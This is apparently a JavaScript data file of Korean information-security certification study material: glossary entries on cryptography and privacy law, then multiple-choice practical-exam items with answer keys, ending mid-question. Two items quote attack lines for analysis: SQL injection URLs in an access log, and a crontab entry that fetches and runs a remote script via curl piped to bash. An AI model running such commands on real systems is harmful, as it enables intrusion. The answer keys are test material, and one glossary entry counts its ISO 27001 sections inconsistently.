        "<strong>핵심 정의:</strong> 평문을 비트·바이트 단위로 키스트림과 XOR하는 암호. RC4는 256바이트 상태 배열 기반으로 WEP·SSL 초기 버전에 쓰였으나 키 스트림 편향(처음 256바이트)으로 폐기되었다.",
        "<strong>출제:</strong> 블록 암호(패딩·모드 필요)와 스트림 암호(패딩 불필요·실시간)의 비교, RC4·WEP 사용 금지, ChaCha20이 출제된다.",
        "<strong>함정·암기:</strong> 스트림 암호는 같은 키스트림을 재사용하면 두 암호문의 XOR로 평문이 노출된다(nonce 재사용 금지)."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] CSPRNG (암호학적 안전 난수)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 예측 불가능성을 보장하는 난수 생성기. 세션 ID·salt·IV·토큰 생성에 사용하며 /dev/random·/dev/urandom, Java SecureRandom, Python secrets 모듈이 해당한다.",
        "<strong>출제:</strong> 일반 난수(rand·Math.random, 선형 합동)는 시드 예측이 가능해 보안 용도로 부적합하다는 점이 출제된다.",
        "<strong>함정·암기:</strong> IV·salt는 비밀이 아니지만 '예측 불가'해야 하며, 세션 ID가 짧거나 순차적이면 세션 예측 공격에 노출된다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] 스테가노그래피 (Steganography)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 이미지·음성·문서 등에 데이터를 육안으로 인지되지 않게 은닉하는 기법(LSB 삽입, 워터마크). 암호화(내용을 읽을 수 없게)와 달리 존재 자체를 숨긴다.",
        "<strong>출제:</strong> 암호화와의 차이, 안티포렌식·악성코드 은닉 악용, 탐지(통계 분석·LSB 대조), 포렌식에서의 대응이 출제된다.",
        "<strong>함정·암기:</strong> 스테가노그래피는 기밀성을 보장하지 않으므로 암호화와 병행하며, 원본 대조가 있으면 LSB 분석으로 드러난다."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "관리·법률 필수 용어",
      "title": "[용어] 개인정보 영향평가 (PIA)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 개인정보 처리로 정보주체의 권리가 침해될 위험을 사전에 분석·개선하는 절차. 공공기관은 의무이며 민간은 자율이지만, 100만 명 이상 민감정보 처리 등 일정 요건에서 의무화된다.",
        "<strong>출제:</strong> 영향평가와 사전협의(공공기관), 개인정보보호법 제33조, 평가 항목(처리 목적·범위·수집 출처·보유 기간·제3자 제공)이 출제된다.",
        "<strong>함정·암기:</strong> 영향평가는 '사후 점검'이 아니라 '사전' 절차다. ISMS-P의 위험평가와도 구분한다."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "관리·법률 필수 용어",
      "title": "[용어] 가명정보 / 익명정보 (Pseudonymized / Anonymous)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 가명정보는 추가 정보 없이는 특정 개인을 알아볼 수 없도록 처리한 정보로 통계·연구·공익 기록 목적으로 동의 없이 활용 가능하며, 익명정보는 더 이상 개인을 알아볼 수 없어 개인정보보호법 적용 대상에서 제외된다.",
        "<strong>출제:</strong> 가명처리 적정성 검토, 목적 외 제3자 제공 시 별도 심의, 결합 전문기관(가명정보 결합), 재식별 금지 의무가 출제된다.",
        "<strong>함정·암기:</strong> 가명정보는 여전히 '개인정보'라서 안전조치 의무가 적용된다. 익명정보와 혼동하면 오답이다."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "관리·법률 필수 용어",
      "title": "[용어] 정보주체 권리 (Data Subject Rights)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 정보주체의 권리 5종: 개인정보 처리 현황 열람, 오류 정정·삭제, 처리 정지 요구, 동의 철회, 자동화 결정 거부. 요구 접수 후 <strong>10일 이내</strong> 조치·통지해야 한다.",
        "<strong>출제:</strong> 열람 요구 방법(서면·전자적), 10일 이내 조치, 정정·삭제 요구 시 지체 없이 조치, 처리정지 시 즉시 중단이 출제된다.",
        "<strong>함정·암기:</strong> 열람 제한 사유(법령상 금지·타인 권리 침해)가 있으며, 권리 행사는 대리인도 가능하고 수수료는 원칙적으로 실비 범위다."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "관리·법률 필수 용어",
      "title": "[용어] CPO (개인정보보호책임자)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 개인정보 처리 업무를 총괄하는 책임자. 개인정보보호법상 일정 요건(민감정보·고유식별정보 5만 건 이상 처리 등)에서 지정 의무가 있고, 정당한 사유 없이 불이익 처우를 금지한다.",
        "<strong>출제:</strong> CPO와 CISO의 역할 구분(CPO=개인정보, CISO=정보보호), 지정 기준, 겸직 가능 여부, 연 1회 이상 교육이 출제된다.",
        "<strong>함정·암기:</strong> CPO는 임원급이 아니어도 지정 가능하지만 실질적 권한이 필요하고, 개인정보보호법과 망법의 지정 기준이 다르다."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "관리·법률 필수 용어",
      "title": "[용어] CISO (정보보호 최고책임자)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 정보통신망법에 따라 정보보호 업무를 총괄하는 임원급 책임자. 자산 5조원 이상(또는 5천억원 이상 + ISMS 의무 대상) 기업은 CIO 등 타 업무 총괄 임원과의 겸직이 제한된다.",
        "<strong>출제:</strong> CISO 지정 의무 대상, 겸직 금지 요건, 연 1회 이상 이사회 보고, ISMS-P 인증과의 연계가 출제된다.",
        "<strong>함정·암기:</strong> CISO는 '임원'이어야 하며 실무 담당자 지정으로 갈음할 수 없다. 겸직 제한은 규모 요건에 따른다."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "관리·법률 필수 용어",
      "title": "[용어] ISO/IEC 27001 (정보보호 경영시스템)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 정보보호 경영시스템(ISMS)의 국제 표준으로 PDCA(계획-실행-점검-개선) 사이클과 4개 장(조직 상황·리더십·계획·지원 및 운영·성과평가·개선) 구조를 갖는다. 부속서 A에 통제 항목(2022년판 93개)을 둔다.",
        "<strong>출제:</strong> ISO 27001(인증 요구사항)과 27002(실행 지침)의 차이, 위험 기반 접근, ISMS-P와의 매핑이 출제된다.",
        "<strong>함정·암기:</strong> ISO 27001은 국제 표준 인증, ISMS·ISMS-P는 국내 법정 인증이다. 인증 기관·근거 법령이 다르다."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "관리·법률 필수 용어",
      "title": "[용어] 정보자산 분류 (자산 식별·등급화)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 정보자산을 식별해 기밀성·무결성·가용성(CIA) 관점의 중요도를 평가하고 등급(기밀·대외비·일반 등)을 부여해 차등 보호하는 절차. 자산대장·소유자 지정·주기적 재검토가 포함된다.",
        "<strong>출제:</strong> 자산 분류 기준(3요소), 소유자·관리자·사용자 역할, ISMS-P 2.1·2.2 자산 관리 기준이 출제된다.",
        "<strong>함정·암기:</strong> 분류는 문서 작성으로 끝나지 않고 접근권한·암호화·백업 정책에 반영되어야 하며, 방치된 자산(shadow IT)이 최대 사각지대다."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "관리·법률 필수 용어",
      "title": "[용어] ISMS-P 102개 기준 (국내 인증 기준 체계)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> ISMS-P 인증기준은 1영역 관리체계 수립·운영 16개, 2영역 보호대책 요구사항 64개, 3영역 개인정보 처리단계별 요구사항 22개로 총 102개다. ISMS는 이 중 개인정보 관련 22개를 제외한 80개를 심사한다.",
        "<strong>출제:</strong> 영역별 기준 개수(16·64·22 = 102), ISMS(80개)와 ISMS-P(102개)의 차이, 인증 유효기간 3년·사후심사 주기가 출제된다.",
        "<strong>함정·암기:</strong> 개수와 영역 구분을 뒤섞는 오답이 많다. 1영역 16 / 2영역 64 / 3영역 22를 숫자로 고정해 외운다."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "관리·법률 필수 용어",
      "title": "[용어] 개인정보 국외이전 (Cross-border Transfer)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 개인정보를 국외로 이전하는 경우 정보주체 동의, 법률의 특별 규정, 계약 체결·이행, 인증 등 적법 근거가 필요하며, 이전받는 자·국가·일시·목적·항목·보유기간·거부 방법을 사전에 고지해야 한다.",
        "<strong>출제:</strong> 2023년 개정으로 도입된 국외이전 조항(제28조의8), 동의 요건, 국외 재이전 제한, 보호조치(안전성 확보조치 수준)가 출제된다.",
        "<strong>함정·암기:</strong> 클라우드·SaaS 사용도 국외이전에 해당할 수 있으며, 단순 위탁과 이전의 구분이 실무 함정이다."
      ]
    }
  ]
};

window.INFOSEC_PRACTICAL_DATA = {
  "title": "2026 이기적 정보보안기사 (실기) 100제 & 단답형 족보·실무 가이드 95선",
  "description": "2026 이기적 정보보안기사 올인원 실기 편제 기준 1~4회(단답 50제 + 서술실무 50제) 총 100문항 및 실기 내용별 심층 요약 35선 + 단답형 족보 60선",
  "questions": [
    {
      "id": "prac_r1_q1",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] 리눅스 환경에서 일반 파일 기본 권한 666, 디렉토리 기본 권한 777일 때, 파일은 640(-rw-r-----), 디렉토리는 750(drwxr-x---)으로 생성되도록 지정하는 umask 값은 무엇인가?",
      "choices": [
        "037",
        "022",
        "077",
        "027"
      ],
      "answer": 4,
      "explanation": "디렉토리(777 - 027 = 750), 파일(666 - 027 = 640, 실행비트 미부여)을 만족하는 보안 표준 umask 값은 027입니다.",
      "type": "short"
    },
    {
      "id": "prac_r1_q2",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] 아파치(Apache) 웹 서버에서 디렉토리 인덱싱(디렉토리 내 파일 목록 전체 노출) 취약점을 차단하기 위해 httpd.conf 설정 파일의 Options 지시자에서 반드시 제거해야 하거나 앞에 '-'를 붙여야 하는 옵션 명칭은?",
      "choices": [
        "Indexes",
        "ExecCGI",
        "FollowSymLinks",
        "Includes"
      ],
      "answer": 1,
      "explanation": "Options -Indexes 또는 Indexes 옵션을 제거해야 디렉토리 목록 노출(Directory Listing)을 방지할 수 있습니다.",
      "type": "short"
    },
    {
      "id": "prac_r1_q3",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] 리눅스 시스템에서 현재 활성화된 네트워크 연결 상태, 열린 포트 번호, 그리고 해당 포트를 사용 중인 프로세스 ID(PID)와 프로그램 이름을 숫자로 확인하기 위한 netstat 명령어 옵션 조합은?",
      "choices": [
        "netstat -s",
        "netstat -antp",
        "netstat -r",
        "netstat -i"
      ],
      "answer": 2,
      "explanation": "-a(모든 소켓), -n(IP/포트 숫자로 표시), -t(TCP), -p(프로세스 ID/이름 표시) 옵션인 'netstat -antp'가 침해사고 분석의 기본 명령어입니다.",
      "type": "short"
    },
    {
      "id": "prac_r1_q4",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] 최근 24시간 이내에 수정(Modify)된 파일을 전체 루트 디렉토리(/)부터 검색하기 위한 find 명령어의 올바른 옵션은?",
      "choices": [
        "find / -mtime -1",
        "find / -perm 777",
        "find / -ctime 1",
        "find / -atime +1"
      ],
      "answer": 1,
      "explanation": "-mtime -1은 수정된 지 1일(24시간) 이내인 파일을 의미합니다. (+1: 24시간 이전, 1: 정확히 24~48시간 사이)",
      "type": "short"
    },
    {
      "id": "prac_r1_q5",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] TCP Wrapper 접근 제어 파일(/etc/hosts.allow, /etc/hosts.deny)에서 동일한 IP나 대역이 양쪽 파일 모두에 정의되어 있을 때 적용되는 우선순위 규칙은?",
      "choices": [
        "/etc/hosts.deny 파일이 먼저 적용되어 차단된다.",
        "나중에 수정된 파일이 우선한다.",
        "동일하게 충돌 시 무조건 차단된다.",
        "/etc/hosts.allow 파일이 먼저 적용되어 허용된다."
      ],
      "answer": 4,
      "explanation": "TCP Wrapper는 /etc/hosts.allow를 먼저 확인하고 일치하면 즉시 허용하며, 없을 때 hosts.deny를 확인합니다. 둘 다 없으면 기본 허용됩니다.",
      "type": "short"
    },
    {
      "id": "prac_r1_q6",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] 리눅스 iptables 방화벽에서 외부에서 서버의 22번(SSH) 포트로 들어오는 특정 IP(192.168.1.100)의 모든 TCP 접속 패킷을 폐기(차단)하고 로그를 남기지 않기 위한 명령어로 올바른 것은?",
      "choices": [
        "iptables -D INPUT -p tcp -s 192.168.1.100 --sport 22 -j REJECT",
        "iptables -A FORWARD -p tcp -s 192.168.1.100 -j DROP",
        "iptables -I OUTPUT -p tcp -d 192.168.1.100 --dport 22 -j ACCEPT",
        "iptables -A INPUT -p tcp -s 192.168.1.100 --dport 22 -j DROP"
      ],
      "answer": 4,
      "explanation": "-A INPUT(인바운드 체인 추가), -p tcp(프로토콜), -s(출발지 IP), --dport 22(목적지 포트), -j DROP(폐기)이 정확한 문법입니다.",
      "type": "short"
    },
    {
      "id": "prac_r1_q7",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] Snort IDS 규칙에서 패킷 페이로드 내 바이너리 16진수 바이트열(예: 0x90 0x90 NOP Sled)을 탐지하기 위해 content 옵션 안에서 바이트열을 감싸는 기호는?",
      "choices": [
        "대괄호 ([...])",
        "따옴표 (\"...\")",
        "중괄호 ({...})",
        "파이프 (|...|)"
      ],
      "answer": 4,
      "explanation": "Snort에서 바이너리 바이트값은 파이프(|) 기호로 감쌉니다. 예: content:\"|90 90 90 90|\";",
      "type": "short"
    },
    {
      "id": "prac_r1_q8",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] 리눅스에서 각 사용자별 크론탭(crontab) 작업 설정 파일이 저장되는 표준 디렉토리 경로는?",
      "choices": [
        "/var/spool/cron/",
        "/etc/cron.hourly/",
        "/var/log/cron/",
        "/usr/bin/crontab"
      ],
      "answer": 1,
      "explanation": "각 사용자별 crontab 설정은 /var/spool/cron/ 또는 /var/spool/cron/crontabs/ 디렉토리에 사용자 계정명 파일로 저장됩니다.",
      "type": "short"
    },
    {
      "id": "prac_r1_q9",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] 시스템 명령어 실행 취약점(Command Injection)에서 한 줄에 여러 명령어를 연속으로 실행하거나 앞선 명령어의 성공 여부와 상관없이 뒷 명령어를 실행시키는 셸 메타문자는?",
      "choices": [
        "* (와일드카드, 파일 목록 확장)",
        "$ (변수 참조, 환경값 치환)",
        "> (리디렉션, 출력 방향 전환)",
        "; (세미콜론) 또는 | (파이프)"
      ],
      "answer": 4,
      "explanation": "세미콜론(;)은 이전 명령 종료 후 다음 명령을 순차 실행하며, 파이프(|)는 이전 명령어의 출력을 다음 명령어로 넘겨 임의 명령을 실행하게 만듭니다.",
      "type": "short"
    },
    {
      "id": "prac_r1_q10",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] 자바 시큐어코딩에서 XSS 공격을 방지하기 위해 사용자 입력 문자 중 HTML 특수문자 '<', '>', '&', '\"', '\\''를 안전하게 치환하는 것을 무엇이라 하는가?",
      "choices": [
        "해싱",
        "HTML 인코딩",
        "URL 인코딩",
        "Base64 인코딩"
      ],
      "answer": 2,
      "explanation": "&lt;, &gt;, &amp;, &quot;, &#x27; 등으로 치환하는 HTML Entity 인코딩이 XSS 방어의 필수 조치입니다.",
      "type": "short"
    },
    {
      "id": "prac_r1_q11",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] 개인정보보호법 제34조에 따라 개인정보 유출 시 정보주체에게 지체 없이 통지해야 하는 법정 필수 통지 항목 5가지에 해당하지 않는 것은?",
      "choices": [
        "정보주체가 취할 수 있는 조치 및 피해신고 접수처",
        "유출 사고를 일으킨 해커의 신원 및 IP 주소",
        "개인정보처리자의 대응조치 및 피해 구제절차",
        "유출된 시점과 그 경위",
        "유출된 개인정보의 항목"
      ],
      "answer": 2,
      "explanation": "법정 5대 통지사항은 ①유출 항목, ②유출 시점과 경위, ③피해 최소화 조치, ④대응조치 및 구제절차, ⑤담당부서 및 연락처입니다. 해커 신원은 포함되지 않습니다.",
      "type": "short"
    },
    {
      "id": "prac_r1_q12",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] 디지털 포렌식의 5대 기본 원칙 중 '수집된 디지털 증거가 최초 발견 및 압수 시점부터 법정에 제출될 때까지 위·변조되지 않았음'을 입증하는 원칙은?",
      "choices": [
        "무결성의 원칙",
        "재현성의 원칙",
        "신속성의 원칙",
        "정당성의 원칙",
        "연계보관성의 원칙 (Chain of Custody)"
      ],
      "answer": 1,
      "explanation": "무결성의 원칙(Integrity)은 해시값(MD5, SHA-256) 비교를 통해 증거가 일체 수정·변조되지 않았음을 입증하는 원칙입니다.",
      "type": "short"
    },
    {
      "id": "prac_r1_q13",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] 리눅스 시스템에서 sshd_config 파일 설정 중 root 계정의 원격 직접 접속을 차단하기 위한 설정 지시자와 파라미터 값은?",
      "choices": [
        "DenyUsers guest",
        "PasswordAuthentication no",
        "PermitRootLogin no",
        "AllowUsers root"
      ],
      "answer": 3,
      "explanation": "sshd_config 파일에 'PermitRootLogin no'를 설정하여 관리자 계정의 무차별 대입 직접 침투를 차단합니다.",
      "type": "short"
    },
    {
      "id": "prac_r1_q14",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] 웹 서버의 보안 설정을 위해 서버의 상세 소프트웨어 버전(예: Apache/2.4.52) 정보가 HTTP 응답 헤더(Server:)에 노출되지 않도록 Apache에서 설정하는 지시자는?",
      "choices": [
        "KeepAlive Off (지속 연결을 비활성화)",
        "ServerTokens Prod 및 ServerSignature Off",
        "ServerName localhost (서버 이름을 localhost로 지정)",
        "Timeout 60 (요청 타임아웃을 60초로 설정)"
      ],
      "answer": 2,
      "explanation": "ServerTokens Prod는 Server 헤더에 단순히 'Apache'만 출력하고 세부 OS/모듈 버전을 숨기며, ServerSignature Off는 에러 페이지의 서명을 제거합니다.",
      "type": "short"
    },
    {
      "id": "prac_r1_q15",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] 리눅스 /etc/login.defs 파일에서 패스워드의 최대 사용 기간(일수)과 최소 사용 기간을 지정하는 지시자 명칭의 조합은?",
      "choices": [
        "ACCOUNT_LOCK_DAYS (계정 잠금 기간)",
        "PASS_WARN_AGE (패스워드 만료 경고 일수)",
        "MAX_PASS_AGE (최대 사용 기간, 비표준 지시자)",
        "PASS_MAX_DAYS 및 PASS_MIN_DAYS"
      ],
      "answer": 4,
      "explanation": "/etc/login.defs에서 PASS_MAX_DAYS(최대 유효일수, 예: 90), PASS_MIN_DAYS(최소 변경간격일수), PASS_MIN_LEN(최소길이) 등을 정의합니다.",
      "type": "short"
    },
    {
      "id": "prac_r1_q16",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] KISA 주요정보통신기반시설 기술적 취약점 분석·평가 기준에서 유닉스 root 계정의 환경변수 파일(.profile, .bashrc 등)의 PATH 설정 시 보안상 가장 위험하여 반드시 제거해야 하는 문자는?",
      "choices": [
        "/bin (시스템 기본 실행 파일 경로)",
        "/sbin (관리자용 실행 파일 경로)",
        "/usr/bin (사용자 실행 파일 경로)",
        "현재 디렉토리를 의미하는 '.' (권장하지 않음)"
      ],
      "answer": 4,
      "explanation": "PATH 환경변수에 현재 디렉토리('.')가 앞에 포함되어 있으면 악의적인 공격자가 해당 디렉토리에 트로이목마 명령어(ls 등)를 두고 root가 실행하도록 유도할 수 있습니다.",
      "type": "short"
    },
    {
      "id": "prac_r1_q17",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] 오픈SSL(OpenSSL)에서 TLS 암호화 통신 시 클라이언트와 서버 간 연결 유지를 위한 하트비트 확장 프로토콜의 버퍼 경계 검증 미흡으로 서버의 메모리 데이터가 평문으로 유출되었던 치명적 취약점 명칭은?",
      "choices": [
        "Log4Shell",
        "EternalBlue",
        "POODLE",
        "Shellshock",
        "Heartbleed"
      ],
      "answer": 5,
      "explanation": "Heartbleed 취약점은 OpenSSL의 Heartbeat 요청 패킷 길이 검증 누락으로 최대 64KB의 프로세스 메모리(비밀키, 세션쿠키 등)가 평문으로 유출되는 취약점입니다.",
      "type": "short"
    },
    {
      "id": "prac_r1_q18",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] 리눅스에서 패스워드 무차별 대입 공격(Brute Force)을 방어하기 위해 /etc/pam.d/system-auth에 계정 잠금 모듈을 설정할 때 사용하는 PAM 모듈 이름은?",
      "choices": [
        "pam_unix.so",
        "pam_rootok.so",
        "pam_faillock.so",
        "pam_env.so"
      ],
      "answer": 3,
      "explanation": "계정 로그인 실패 횟수 초과 시 잠금(lock)을 처리하는 표준 모듈은 pam_faillock.so (최신 RHEL) 또는 pam_tally2.so (이전 버전)입니다.",
      "type": "short"
    },
    {
      "id": "prac_r1_q19",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] 윈도우 시스템에서 파일 및 폴더의 공유 권한 및 NTFS 접근 제어 목록(ACL)을 커맨드라인에서 확인하고 수정하기 위해 사용하는 표준 명령어는?",
      "choices": [
        "takeown",
        "attrib",
        "icacls",
        "net share"
      ],
      "answer": 3,
      "explanation": "icacls는 윈도우 파일/디렉토리의 DACL 및 SACL 접근 권한을 확인하고 부여·제거하는 핵심 보안 명령어입니다.",
      "type": "short"
    },
    {
      "id": "prac_r1_q20",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] 리눅스에서 디스크 용량 고갈로 인한 시스템 불능을 막기 위해 사용자별, 그룹별로 사용할 수 있는 디스크 공간 및 파일 개수(i-node)를 제한하는 기능은?",
      "choices": [
        "LVM",
        "RAID",
        "Swap Partition",
        "Disk Quota"
      ],
      "answer": 4,
      "explanation": "디스크 쿼터(Quota)는 사용자/그룹의 디스크 블록 사용량 및 아이노드 생성 수를 제한하여 DoS를 방어합니다.",
      "type": "short"
    },
    {
      "id": "prac_r1_q21",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] 침해사고 분석 시 살아있는(Live) 시스템의 휘발성 데이터(Volatile Data) 수집 시 보존 순서(Order of Volatility)에서 가장 먼저 수집해야 하는 것은?",
      "choices": [
        "물리적 RAM 메모리",
        "CPU 레지스터 및 캐시 메모리",
        "네트워크 상태 정보",
        "하드디스크 파일 시스템"
      ],
      "answer": 2,
      "explanation": "휘발성 데이터 수집 순서는 레지스터/캐시 -> 라우팅테이블/ARP캐시/프로세스테이블 -> 물리 메모리(RAM) -> 임시 파일 -> 디스크 순입니다.",
      "type": "short"
    },
    {
      "id": "prac_r1_q22",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] 유닉스 시스템에서 계정의 셸(Shell)이 '/bin/false' 또는 '/sbin/nologin'으로 설정되어 있는 계정의 보안적 의미는?",
      "choices": [
        "최고 관리자 root 권한을 위임받은 계정이다.",
        "임시 비밀번호가 발급된 계정이다.",
        "시스템 대화형 로그인이 불가능한 서비스 전용 데몬 계정이다.",
        "SSH 원격 접속만 가능한 계정이다."
      ],
      "answer": 3,
      "explanation": "/sbin/nologin 및 /bin/false는 서비스 구동용 데몬 계정이 대화형 터미널 셸을 획득하지 못하도록 로그인 접근을 원천 차단하는 설정입니다.",
      "type": "short"
    },
    {
      "id": "prac_r1_q23",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] 패킷 덤프 도구인 tcpdump에서 192.168.1.50 IP와 통신하는 모든 트래픽 중 포트가 80번이 아닌 트래픽만을 필터링하는 옵션 표현식은?",
      "choices": [
        "tcpdump dst 192.168.1.50",
        "tcpdump host 192.168.1.50 and not port 80",
        "tcpdump -i eth0 port 80",
        "tcpdump src 192.168.1.50 or port 80"
      ],
      "answer": 2,
      "explanation": "BPF(Berkeley Packet Filter) 문법에 따라 'host 192.168.1.50 and not port 80'으로 조합합니다.",
      "type": "short"
    },
    {
      "id": "prac_r1_q24",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] 데이터 무결성 검증을 위해 리눅스 환경에서 특정 파일(sample.tar.gz)의 SHA-256 해시값을 생성하고 검증하는 표준 명령어는?",
      "choices": [
        "hash -sha256 sample.tar.gz",
        "cksum -a 256 sample.tar.gz",
        "sha256sum sample.tar.gz",
        "md5sum -c sample.tar.gz"
      ],
      "answer": 3,
      "explanation": "리눅스에서는 sha256sum, sha1sum, md5sum 명령어를 사용하여 표준 체크섬 해시를 계산 및 검증합니다.",
      "type": "short"
    },
    {
      "id": "prac_r1_q25",
      "exam": 1,
      "exam_name": "1회 실기 단답형 핵심 족보",
      "subject_id": 1,
      "subject_name": "1영역: 단답형 핵심 족보",
      "prompt": "[단답형] 리눅스 파일 시스템에서 파일에 설정할 경우 소유자나 root라 할지라도 파일을 삭제, 수정, 이름 변경하거나 링크를 걸 수 없도록 잠그는 chattr 명령어의 불변(Immutable) 속성 플래그는?",
      "choices": [
        "+u (Undeletable)",
        "+a (Append only)",
        "+s (Secure deletion)",
        "+i (Immutable)"
      ],
      "answer": 4,
      "explanation": "'chattr +i 파일명'을 적용하면 파일에 불변 속성이 부여되어 백도어 침투나 로그 삭제를 방지할 수 있습니다.",
      "type": "short"
    },
    {
      "id": "prac_r2_q1",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 2,
      "subject_name": "2영역: 시스템/네트워크 실무",
      "prompt": "[로그 분석] 다음 아파치 access.log 기록을 분석하여 시도된 공격 유형을 식별하시오.\n\n192.168.10.15 - - [12/Nov/2026:14:22:01 +0900] \"GET /board/view.php?id=1%20UNION%20SELECT%20null,username,password%20FROM%20users--%20 HTTP/1.1\" 200 4521\n192.168.10.15 - - [12/Nov/2026:14:22:05 +0900] \"GET /board/view.php?id=1%20UNION%20SELECT%201,table_name,3%20FROM%20information_schema.tables--%20 HTTP/1.1\" 200 8920",
      "choices": [
        "Command Injection (명령어 삽입)",
        "Directory Traversal (경로 조작)",
        "Union-Based SQL Injection (SQL 인젝션)",
        "Cross-Site Scripting (XSS)"
      ],
      "answer": 3,
      "explanation": "id 파라미터에 UNION SELECT 구문과 information_schema 메타데이터를 결합하여 사용자 계정과 DB 스키마를 유출하는 전형적인 Union-Based SQL Injection 공격입니다.",
      "type": "essay"
    },
    {
      "id": "prac_r2_q2",
      "exam": 2,
      "exam_name": "2회 실기 서술·실무형 분석",
      "subject_id": 2,
      "subject_name": "2영역: 시스템/네트워크 실무",
      "prompt": "[시스템 점검] 침해 의심 리눅스 서버의 crontab에서 다음 예약 작업이 발견되었다. 분석과 대응으로 가장 올바른 것은?\n\n*/5 * * * * curl -s http://203.0.113.9/x.sh | bash",
      "choices": [
        "정기 패키지 업데이트 작업이므로 별도 조치 없이 유지하면 된다",
        "시스템 로그 로테이션 작업으로, logrotate 설정과 비교해 정상 여부만 확인하면 된다",
        "외부 스크립트를 5분마다 내려받아 실행하는 악성 예약 작업으로, 삭제·차단하고 외부 통신 이력을 조사한다",
        "관리자의 수동 점검 작업이므로 실행 결과만 확인하면 된다"
      ],
      "answer": 3,
